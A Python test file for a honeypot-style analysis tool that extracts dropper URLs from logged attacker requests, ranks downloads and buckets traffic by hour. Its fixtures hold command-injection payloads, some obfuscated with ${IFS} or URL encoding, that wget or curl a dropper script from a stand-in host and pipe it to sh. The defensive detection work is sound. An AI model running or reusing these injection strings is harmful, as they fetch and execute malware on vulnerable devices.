from datetime import UTC, date, datetime, timedelta

import pytest
from psycopg import AsyncConnection

from attenborough.db import queries
from attenborough.patterns import (
    HOURS_PER_DAY,
    REFRESH_INTERVAL,
    WINDOW_DAYS,
    LatestPatterns,
    Patterns,
    day_activity,
    download_urls,
    top_downloads,
    window_days,
)

TODAY = date(2026, 10, 3)
NOW = datetime(2026, 10, 3, 12, tzinfo=UTC)
DROPPER_URL = "http://198.51.100.9:8080/dlr.sh"


def downloader_request(
    path: str = "/",
    query: str | None = None,
    body: str | None = None,
    ip_address: str = "192.0.2.1",
    hit_id: int = 1,
) -> queries.ListDownloaderRequestsSinceRow:
    return queries.ListDownloaderRequestsSinceRow(
        id_=hit_id,
        ip_address=ip_address,
        occurred_at=NOW,
        path=path,
        query=query,
        body=None if body is None else memoryview(body.encode()),
    )


@pytest.mark.parametrize(
    "request_",
    [
        downloader_request(body=f"ping=1; cd /tmp; wget -qO- {DROPPER_URL}|sh"),
        downloader_request(
            "/setup.cgi",
            query=f"cmd=cd${{IFS}}/tmp;wget${{IFS}}{DROPPER_URL}${{IFS}}-O${{IFS}}.s",
        ),
        downloader_request(
            "/param.cgi",
            query="NTP_server=$(wget+-q+http%3A%2F%2F198.51.100.9%3A8080%2Fdlr.sh+-O+.s)",
        ),
        downloader_request(body=f"pingAddr=127.0.0.1%3Bcurl+-s+{DROPPER_URL}%7Csh"),
        downloader_request(body=f"cmd=wget+-q+-O+/tmp/l+{DROPPER_URL}+2>/dev/null"),
    ],
)
def test_a_downloaders_url_is_found_however_the_payload_is_encoded(
    request_: queries.ListDownloaderRequestsSinceRow,
):
    assert download_urls(request_) == {DROPPER_URL}


def test_curl_as_a_user_agent_or_a_word_names_no_url():
    assert (
        download_urls(downloader_request("/curl-file.php", query="u=curl/7.74.0"))
        == set()
    )


def test_downloads_count_each_request_once_and_rank_by_addresses():
    other = "http://203.0.113.80/x86"
    requests = [
        downloader_request(body=f"wget {other}; wget {other}", hit_id=3),
        downloader_request(
            body=f"wget {DROPPER_URL}", ip_address="192.0.2.2", hit_id=2
        ),
        downloader_request(body=f"wget {DROPPER_URL}", hit_id=1),
    ]
    downloads = top_downloads(requests)
    assert [(d.url, d.requests, d.addresses, d.latest_hit_id) for d in downloads] == [
        (DROPPER_URL, 2, 2, 2),
        (other, 1, 1, 3),
    ]


def test_the_window_is_whole_days_ending_today():
    days = window_days(TODAY)
    assert len(days) == WINDOW_DAYS
    assert days[-1] == TODAY
    assert days == sorted(days)


def test_each_day_has_every_hour_with_zeros_where_nothing_came():
    days = window_days(TODAY)
    rows = [
        queries.CountRequestsPerHourSinceRow(
            hour=datetime(2026, 10, 3, 4, tzinfo=UTC), requests=327
        ),
        queries.CountRequestsPerHourSinceRow(
            hour=datetime(2026, 10, 3, 23, tzinfo=UTC), requests=1
        ),
    ]
    activity = day_activity(days, rows)
    assert [day.day for day in activity] == days
    assert all(len(day.requests_by_hour) == HOURS_PER_DAY for day in activity)
    today = activity[-1].requests_by_hour
    assert (today[4], today[23], sum(today)) == (327, 1, 328)
    assert sum(sum(day.requests_by_hour) for day in activity[:-1]) == 0


@pytest.mark.anyio
async def test_the_figures_are_recomputed_only_after_the_refresh_interval(
    db_conn: AsyncConnection,
):
    computed: list[datetime] = []

    async def compute(_: AsyncConnection, now: datetime) -> Patterns:
        computed.append(now)
        return Patterns.model_construct(computed_at=now)

    latest = LatestPatterns(compute)
    first = await latest.get(db_conn, NOW)
    assert (
        await latest.get(db_conn, NOW + REFRESH_INTERVAL - timedelta(seconds=1))
        is first
    )
    assert await latest.get(db_conn, NOW + REFRESH_INTERVAL) is not first
    assert computed == [NOW, NOW + REFRESH_INTERVAL]
